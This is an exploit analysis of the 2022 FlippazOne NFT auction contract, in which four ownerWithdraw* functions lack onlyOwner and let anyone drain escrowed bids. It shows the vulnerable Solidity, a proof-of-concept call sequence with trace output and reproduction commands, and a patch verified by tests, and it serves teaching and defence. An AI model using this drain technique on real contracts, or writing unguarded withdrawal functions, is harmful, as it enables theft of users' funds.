# FlippazOne Exploit — Missing `onlyOwner` on the Fund-Withdrawal Functions

> **Vulnerability classes:** vuln/access-control/missing-modifier · vuln/access-control/missing-auth

> **Reproduction:** the PoC compiles & runs in an isolated Foundry project at
> [this project folder](.) (the umbrella DeFiHackLabs repo contains many unrelated
> PoCs that do not whole-compile under `forge test`, so this one was extracted).
> Full verbose trace: [output.txt](output.txt).
> Verified vulnerable source: [sources/FlippazOne_E85A08/FlippazOne.sol](sources/FlippazOne_E85A08/FlippazOne.sol).

---

## Key info

| | |
|---|---|
| **Loss** | The entire ETH balance held by the auction contract. In the forked PoC the contract held **1.15 ETH** of honest bidders' funds, and the attacker walked off with the full **3.15 ETH** balance (1.15 victim + its own 2.0 ETH bid), netting **+1.15 ETH** of other people's money. |
| **Vulnerable contract** | `FlippazOne` — [`0xE85A08Cf316F695eBE7c13736C8Cc38a7Cc3e944`](https://etherscan.io/address/0xE85A08Cf316F695eBE7c13736C8Cc38a7Cc3e944#code) |
| **Victim** | Anyone who placed a bid in the auction; their escrowed ETH sat in the contract balance with no access control protecting it. |
| **Attacker (PoC)** | `msg.sender` = `0x1804c8AB1F12E6bbf3894d4083f33e07309d1f38` (DefaultSender); withdrawal recipient `alice` = `0x7E5F4552091A69125d5DfCb7b8C2659029395Bdf` (`vm.addr(1)`) |
| **Chain / block / date** | Ethereum mainnet / **15,083,765** / ~July 2022 |
| **Compiler (deployed)** | Solidity **v0.8.15+commit.e14f2714**, optimizer enabled (200 runs) |
| **Bug class** | Broken access control — fund-moving functions missing the `onlyOwner` modifier (CWE-284 / SWC-105 unprotected withdrawal) |

---

## TL;DR

`FlippazOne` is a single-NFT (`MAX_SUPPLY = 1`) English-auction contract. Bidders send ETH via
`bid()`, and that ETH accumulates in the contract's balance until the owner withdraws the winning
proceeds. Four functions move that ETH out:

```solidity
function ownerWithdraw()                public { ... }
function ownerWithdrawTo(address)       public { ... }
function ownerWithdrawAll()             public { ... }
function ownerWithdrawAllTo(address)    public { ... }
```

Their names promise owner-only semantics, but **none of them carries the `onlyOwner` modifier**
([FlippazOne.sol:1342-1362](sources/FlippazOne_E85A08/FlippazOne.sol#L1342-L1362)). They are plain
`public` functions. `ownerWithdrawAllTo(toAddress)` simply forwards `address(this).balance` to an
arbitrary `toAddress` chosen by the caller — so **any account can drain the entire contract balance to
itself at any time**, with no preconditions.

The PoC: bid 2 ETH into a contract that already holds 1.15 ETH of honest bids, then call
`ownerWithdrawAllTo(alice)`. The contract's whole 3.15 ETH balance lands in `alice`. The attacker
recovers its own 2 ETH and pockets the 1.15 ETH of victim funds.

---

## Background — what FlippazOne does

`FlippazOne` ([source](sources/FlippazOne_E85A08/FlippazOne.sol)) is an `ERC721` + `Ownable` contract
that auctions off a single token:

- **Bidding** — `bid()` ([:1248-1267](sources/FlippazOne_E85A08/FlippazOne.sol#L1248-L1267)) is
  payable. Each bid adds `msg.value` to `bids[msg.sender]`, must beat `highestBid + minBidStep`
  (0.25 ETH), and the ETH stays in the contract. There is no per-bid escrow accounting that ties a
  specific balance to a specific bidder beyond the `bids` mapping.
- **Buy-now / end** — `buyNow()` and `endAuction()` mint the NFT to the winner and mark the auction
  ended.
- **Refunds** — `refundBids()` ([:1326-1335](sources/FlippazOne_E85A08/FlippazOne.sol#L1326-L1335))
  loops over losing bidders and returns their ETH after the auction ends. `bidderWithdraw()`
  ([:1364-1371](sources/FlippazOne_E85A08/FlippazOne.sol#L1364-L1371)) lets a non-winning bidder pull
  their own bid back.
- **Owner payout** — the four `ownerWithdraw*` functions are meant to let the project owner sweep the
  winning proceeds / leftover balance.

The contract correctly uses `onlyOwner` on its *administrative* setters — `editBaseUri`,
`editBuyNowMultipler`, `editMinBidStep`, `editDuration`, `startAuction`
([:1203-1237](sources/FlippazOne_E85A08/FlippazOne.sol#L1203-L1237)). The author clearly knew about
the modifier and applied it deliberately to the config functions. It was simply **forgotten on the
four functions that actually move money** — the highest-value functions in the contract.

State at the fork block (block 15,083,765): the auction is live, `bids` already contains
entries from real bidders, and `address(FlippazOne).balance == 1.15 ETH` (`1150000000000000000` wei,
visible in the first log line of [output.txt](output.txt)).

---

## The vulnerable code

### The four unprotected withdrawal functions

```solidity
function ownerWithdraw() public  {                                   // ← public, no onlyOwner
    require(auctionEnded || block.timestamp > auctionEndTimestamp, "Cannot withdraw until auction is ended");
    (bool success, ) = owner().call{value: highestBid}("");
    require(success, "Failed to withdraw funds.");
}

function ownerWithdrawTo(address toAddress) public  {                // ← public, no onlyOwner
    require(auctionEnded || block.timestamp > auctionEndTimestamp, "Cannot withdraw until auction is ended");
    (bool success, ) = toAddress.call{value: highestBid}("");         // arbitrary recipient
    require(success, "Failed to withdraw funds.");
}

function ownerWithdrawAll() public  {                                 // ← public, no onlyOwner
    (bool success, ) = owner().call{value: address(this).balance}("");
    require(success, "Failed to withdraw funds.");
}

function ownerWithdrawAllTo(address toAddress) public  {              // ← public, no onlyOwner
    (bool success, ) = toAddress.call{value: address(this).balance}(""); // ⚠️ ENTIRE balance → caller's choice
    require(success, "Failed to withdraw funds.");
}
```

[FlippazOne.sol:1342-1362](sources/FlippazOne_E85A08/FlippazOne.sol#L1342-L1362)

The most dangerous of the four is `ownerWithdrawAllTo`:

- It sends `address(this).balance` — i.e. **everything**, not just `highestBid`.
- It sends to a caller-supplied `toAddress` — so the caller doesn't even need to control the
  `owner()` address.
- It has **no timing precondition** — unlike `ownerWithdraw`/`ownerWithdrawTo`, it doesn't even
  require the auction to be over. It is callable at any moment of a live auction.

### Compare: the modifier *was* applied to admin setters

```solidity
function editMinBidStep(uint256 newMinBidStep) public onlyOwner{ ... }   // ← onlyOwner present
function startAuction() public onlyOwner{ ... }                          // ← onlyOwner present
```

[FlippazOne.sol:1212-1237](sources/FlippazOne_E85A08/FlippazOne.sol#L1212-L1237)

The contract inherits a fully working `Ownable` with the `onlyOwner` modifier
([:1082-1085](sources/FlippazOne_E85A08/FlippazOne.sol#L1082-L1085)). The fix was one keyword per
function; it was simply omitted on the fund-handling code.

---

## Root cause — why it was possible

Solidity functions default to the `public` visibility/permission of whatever access control you put on
them; there is no implicit "owner-only because the name starts with `owner`". The four
`ownerWithdraw*` functions encode the *intended* trust boundary purely in their **names**, and the
implementation forgot to enforce it with a modifier.

> A function called `ownerWithdrawAllTo` that forwards `address(this).balance` to an
> attacker-chosen address, with no `onlyOwner` and no auction-state precondition, is a public
> "send me all your ETH" button.

The composition of decisions that turned a naming convention into a critical bug:

1. **No `onlyOwner`.** The single missing modifier removes the entire access-control boundary.
2. **Arbitrary recipient.** `toAddress` is caller-controlled, so the attacker doesn't need to be (or
   compromise) `owner()` — it just names itself.
3. **`address(this).balance`, not `highestBid`.** The function drains the *whole* pot, including every
   other bidder's escrowed ETH, not merely the winning bid.
4. **No timing guard on the `*All*` variants.** `ownerWithdrawAll` / `ownerWithdrawAllTo` don't even
   require `auctionEnded`, so the funds can be swept while the auction is still active and bidders'
   ETH is still locked in.

The refund/escrow logic (`bids` mapping, `refundBids`, `bidderWithdraw`) is rendered meaningless: a
bidder's recorded `bids[...]` balance is just a number, while the actual ETH backing it has already
been carried off through the unprotected sweep.

---

## Preconditions

- The contract holds ETH (any `bid()` activity, or proceeds left in the contract). At the fork block
  it held **1.15 ETH** of honest bids.
- That's it. `ownerWithdrawAllTo` has **no access-control, no auction-state, and no timing
  precondition**. Any externally-owned account or contract can call it in a single transaction.
- The PoC's preliminary `bid{value: 2 ether}()` is **not required** for the exploit — it merely
  demonstrates that even the attacker's own freshly-deposited funds come straight back out, and it
  inflates the drained amount. A pure attacker could skip the bid and call `ownerWithdrawAllTo` on the
  existing 1.15 ETH directly.

---

## Attack walkthrough (with on-chain numbers from the trace)

All values are taken directly from the logs and call trace in
[output.txt](output.txt). 1 ETH = `1e18` wei.

| # | Step | Call | Contract ETH balance | Attacker / Alice gain |
|---|------|------|---------------------:|----------------------:|
| 0 | **Initial** | — | 1.15 ETH (`1.15e18`) | — |
| 1 | **Bid** (optional, inflates pot) | `FlippazOne.bid{value: 2 ETH}()` as `msg.sender` | 3.15 ETH (`3.15e18`) | attacker has 2 ETH escrowed |
| 2 | **Drain** | `FlippazOne.ownerWithdrawAllTo(alice)` | **0** | `alice` receives **3.15 ETH** via `fallback{value: 3.15e18}` |

Trace evidence (verbatim from [output.txt](output.txt)):

```
Before exploiting, ETH balance of FlippazOne Contract:: 1150000000000000000
After bidding,      ETH balance of FlippazOne Contract:: 3150000000000000000
After exploiting,   ETH balance of FlippazOne Contract:: 0
ETH balance of attacker Alice::                          3150000000000000000

├─ [98225] FlippazOne::bid{value: 2000000000000000000}()
│   └─ ← [Stop]
├─ [9816] FlippazOne::ownerWithdrawAllTo(0x7E5F4552091A69125d5DfCb7b8C2659029395Bdf)
│   ├─ [0] 0x7E5F...395Bdf::fallback{value: 3150000000000000000}()
│   │   └─ ← [Stop]
│   └─ ← [Stop]
```

Note the `bid()` call's storage diff at slot `19`
(`highestBid: 0x0ff5...0000 (1.15 ETH) → 0x1bc1...0000 (2 ETH)`) and slot `26`
(`totalBidAddresses: 1 → 2`) — confirming there was already one prior real bidder (the 1.15 ETH
`highestBid`) before the attacker arrived.

### Profit / loss accounting (ETH)

| Direction | Amount |
|---|---:|
| Attacker bid into the contract (step 1) | 2.00 |
| Attacker / Alice received from drain (step 2) | 3.15 |
| **Net to attacker** | **+1.15** |
| **Loss to honest bidder(s)** | **1.15** (their entire escrowed bid) |

The +1.15 ETH net profit equals, to the wei, the pre-existing honest-bidder balance — the attacker
simply walked off with everyone else's escrowed ETH, getting its own 2 ETH bid back in the process.
The auction contract is left with **0** ETH, so any subsequent `refundBids()` / `bidderWithdraw()`
call by a real bidder reverts on the ETH `call` (`"Failed to withdraw funds."`).

---

## Diagrams

### Sequence of the attack

```mermaid
sequenceDiagram
    autonumber
    actor V as "Honest bidder(s)"
    actor A as "Attacker (msg.sender)"
    participant F as "FlippazOne (auction)"
    actor Al as "Alice (attacker recipient)"

    Note over F: Initial balance 1.15 ETH<br/>(honest bids escrowed)

    V->>F: "bid{value: 1.15 ETH}() (earlier)"
    Note over F: highestBid = 1.15 ETH<br/>balance = 1.15 ETH

    rect rgb(227,242,253)
    Note over A,F: "Step 1 — optional: bid to inflate the pot"
    A->>F: "bid{value: 2 ETH}()"
    Note over F: balance = 3.15 ETH
    end

    rect rgb(255,235,238)
    Note over A,F: "Step 2 — the exploit (no onlyOwner!)"
    A->>F: "ownerWithdrawAllTo(alice)"
    F->>Al: "call{value: address(this).balance = 3.15 ETH}()"
    Al-->>F: "fallback() OK"
    Note over F: balance = 0
    end

    Note over Al: "Alice holds 3.15 ETH"
    Note over A: "Net +1.15 ETH (the honest bidders' funds)"
    Note over V: "refundBids()/bidderWithdraw() now revert — pot is empty"
```

### Permission decision inside `ownerWithdrawAllTo`

```mermaid
flowchart TD
    Start(["ownerWithdrawAllTo(toAddress) — PUBLIC"]) --> Check{"onlyOwner modifier present?"}
    Check -- "EXPECTED: yes" --> Owner["only owner() can sweep proceeds"]
    Check -- "ACTUAL: NO modifier" --> Anyone["⚠️ ANY caller proceeds"]
    Anyone --> Timing{"auction-state / timing guard?"}
    Timing -- "ACTUAL: none on *All* variants" --> Send["toAddress.call{value: address(this).balance}()"]
    Send --> Drain(["⚠️ Entire contract balance sent<br/>to caller-chosen address"])

    style Anyone fill:#ffcdd2,stroke:#c62828,stroke-width:2px
    style Send fill:#ffcdd2,stroke:#c62828,stroke-width:2px
    style Drain fill:#ffcdd2,stroke:#c62828,stroke-width:2px
    style Owner fill:#c8e6c9,stroke:#2e7d32
```

### Contract balance state evolution

```mermaid
stateDiagram-v2
    [*] --> Honest
    Honest: Honest pot<br/>balance = 1.15 ETH<br/>(real bidders escrowed)
    Inflated: After attacker bid<br/>balance = 3.15 ETH<br/>(1.15 victim + 2.0 attacker)
    Drained: After ownerWithdrawAllTo(alice)<br/>balance = 0<br/>⚠️ all ETH gone to Alice

    Honest --> Inflated: bid{value#58; 2 ETH}() (optional)
    Inflated --> Drained: ownerWithdrawAllTo(alice)<br/>(no onlyOwner)
    Drained --> [*]: refundBids()/bidderWithdraw() revert
```

---

## Remediation

1. **Add `onlyOwner` to every fund-moving function.** The minimal, complete fix:
   ```solidity
   function ownerWithdraw()             public onlyOwner { ... }
   function ownerWithdrawTo(address)    public onlyOwner { ... }
   function ownerWithdrawAll()          public onlyOwner { ... }
   function ownerWithdrawAllTo(address) public onlyOwner { ... }
   ```
   The contract already inherits a working `Ownable`/`onlyOwner`; this is a one-keyword-per-function
   change.
2. **Don't sweep escrowed bidder funds with `address(this).balance`.** The owner should only ever be
   able to withdraw the *settled winning proceeds* (e.g. `highestBid` after the auction has ended and
   the NFT delivered), never the full balance that still backs un-refunded losing bids. Track an
   explicit `pendingOwnerProceeds` accumulator and withdraw against that, so that `bids[...]` of losing
   bidders always remains fully collateralized.
3. **Gate withdrawals on auction state.** The `*All*` variants have no `auctionEnded` /
   `auctionEndTimestamp` precondition at all; even the owner should not be able to pull funds while the
   auction is live and bids are refundable.
4. **Adopt a pull-over-push settlement model.** Have each participant (winner pays, losers refund)
   withdraw their own balance via per-address accounting, eliminating any "withdraw the whole pot"
   surface entirely.
5. **Treat function naming as documentation, not enforcement.** A name like `ownerWithdraw*` must be
   backed by an actual modifier; add access-control unit tests asserting that calls from non-owner
   accounts revert.

---

## Fix

**Restrict the four ownerWithdraw* functions to the owner.** `ownerWithdraw`, `ownerWithdrawTo`,
`ownerWithdrawAll` and `ownerWithdrawAllTo` get the `onlyOwner` modifier that `FlippazOne` already
inherits from `Ownable` and already uses on its admin setters. Each change replaces the blank in
`public  {` with `onlyOwner`, so no line moves; storage layout, interface and the functions'
bodies (including the timing guard on `ownerWithdraw` / `ownerWithdrawTo`) are unchanged.

```diff
-    function ownerWithdraw() public  {
+    function ownerWithdraw() public onlyOwner {
         require(auctionEnded || block.timestamp > auctionEndTimestamp, "Cannot withdraw until auction is ended");
         (bool success, ) = owner().call{value: highestBid}("");
         require(success, "Failed to withdraw funds.");
     }
 
-    function ownerWithdrawTo(address toAddress) public  {
+    function ownerWithdrawTo(address toAddress) public onlyOwner {
         require(auctionEnded || block.timestamp > auctionEndTimestamp, "Cannot withdraw until auction is ended");
         (bool success, ) = toAddress.call{value: highestBid}("");
         require(success, "Failed to withdraw funds.");
     }
 
-    function ownerWithdrawAll() public  {
+    function ownerWithdrawAll() public onlyOwner {
         (bool success, ) = owner().call{value: address(this).balance}("");
         require(success, "Failed to withdraw funds.");
     }
 
-    function ownerWithdrawAllTo(address toAddress) public  {
+    function ownerWithdrawAllTo(address toAddress) public onlyOwner {
         (bool success, ) = toAddress.call{value: address(this).balance}("");
         require(success, "Failed to withdraw funds.");
     }
```

**Why it stops the exploit.** The attack's only real step is a stranger calling
`ownerWithdrawAllTo(alice)`. With the fix, `onlyOwner` checks `owner() == msg.sender` before the
body runs; the attacker is not the owner, so the call reverts with
`Ownable: caller is not the owner` and the `toAddress.call{value: address(this).balance}` never
executes. The attacker's 2 ETH `bid()` still goes through, but it is now an ordinary bid: alice
receives 0 and the auction keeps all 3.15 ETH (the earlier 1.15 ETH of bids plus the attacker's
2 ETH, still booked in `bids[attacker]`).

**Provenance.** The incident thread cited by DeFiHackLabs
([bertcmiller](https://twitter.com/bertcmiller/status/1544496577338826752)) names the cause: a
withdrawal function that lets anyone drain all the contract's ETH, which MEV bots fought over a
few hours after launch. No fix commit or fixed redeploy of `FlippazOne` was found, so the code
change is ours: item 1 of the Remediation above, using the contract's own modifier. It only
restores the intended access boundary; the owner can still sweep `address(this).balance`
(Remediation item 2 is a separate design change and is not part of this patch).

**Verified with Foundry.** The patched source
([patch/src/FlippazOne.sol](patch/src/FlippazOne.sol)) is compiled with the on-chain contract's
exact compiler settings (0.8.15, 200 runs) and etched over `FlippazOne` at the fork block
([patch/runtime/](patch/runtime/0xe85a08cf316f695ebe7c13736c8cc38a7cc3e944.hex)).
[test/FlippazOne_patch.sol](test/FlippazOne_patch.sol) runs the same two calls against both
versions. The offline fork state holds only the slots the original PoC touched, so `owner()`
reads as zero there; the owner-side tests store the real owner (the deployer,
`0x7F377Ee9…d9D3`) into `Ownable._owner` (slot 7).

```bash
_shared/run_poc.sh 2022-07-FlippazOne_exp -vv
```

| Test | Result |
|---|---|
| `test_vulnerable_contractDrained` (control, original code) | PASS: alice receives 3.15 ETH, `FlippazOne` left with 0 |
| `test_patched_exploitBlocked` (same attack, patched code) | PASS: `ownerWithdrawAllTo` reverts with `Ownable: caller is not the owner`; alice 0 ETH, `FlippazOne` keeps 3.15 ETH, `bids[attacker]` = 2 ETH |
| `test_patched_nonOwnerCannotWithdraw` (all four variants) | PASS: after the auction ends, a non-owner's call to each `ownerWithdraw*` reverts; balance unchanged |
| `test_patched_ownerCanStillWithdraw` (owner payout works) | PASS: the owner collects the 2 ETH `highestBid` after the auction end (and is refused before it), then sweeps the remaining 1.15 ETH |
| `test_patched_outbidBidderCanWithdraw` (bidding works) | PASS: two bids of 2 and 3 ETH; the outbid bidder gets 2 ETH back via `bidderWithdraw` |

**Try it.** In the EVM Playground above, switch from **Vulnerable** to **Patched** to replay the
same attack against the fixed contract. "Go to the fix" stops on the `onlyOwner` check that
rejects the attacker's `ownerWithdrawAllTo` call.

---

## How to reproduce

The PoC was extracted into a standalone Foundry project (the umbrella DeFiHackLabs repo has many
unrelated PoCs that fail to whole-compile under `forge test`):

```bash
_shared/run_poc.sh 2022-07-FlippazOne_exp -vvvvv
```

- RPC: an Ethereum **mainnet archive** endpoint is required (the fork pins block 15,083,765, from
  ~July 2022). `foundry.toml` uses an Infura mainnet endpoint; any archive provider serving historical
  state at that block works. Pruned full nodes will fail with `header not found` / `missing trie node`.
- Result: `[PASS] testExploit()`.

Expected tail (from [output.txt](output.txt)):

```
Ran 1 test for test/FlippazOne_exp.sol:ContractTest
[PASS] testExploit() (gas: 137009)
Logs:
  Before exploiting, ETH balance of FlippazOne Contract:: 1150000000000000000
  After bidding, ETH balance of FlippazOne Contract:: 3150000000000000000
  After exploiting, ETH balance of FlippazOne Contract:: 0
  ETH balance of attacker Alice:: 3150000000000000000

Suite result: ok. 1 passed; 0 failed; 0 skipped
```

---

*Reference: DeFiHackLabs — FlippazOne, Ethereum, missing access control on `ownerWithdraw*`. SlowMist Hacked archive — https://hacked.slowmist.io/ .*
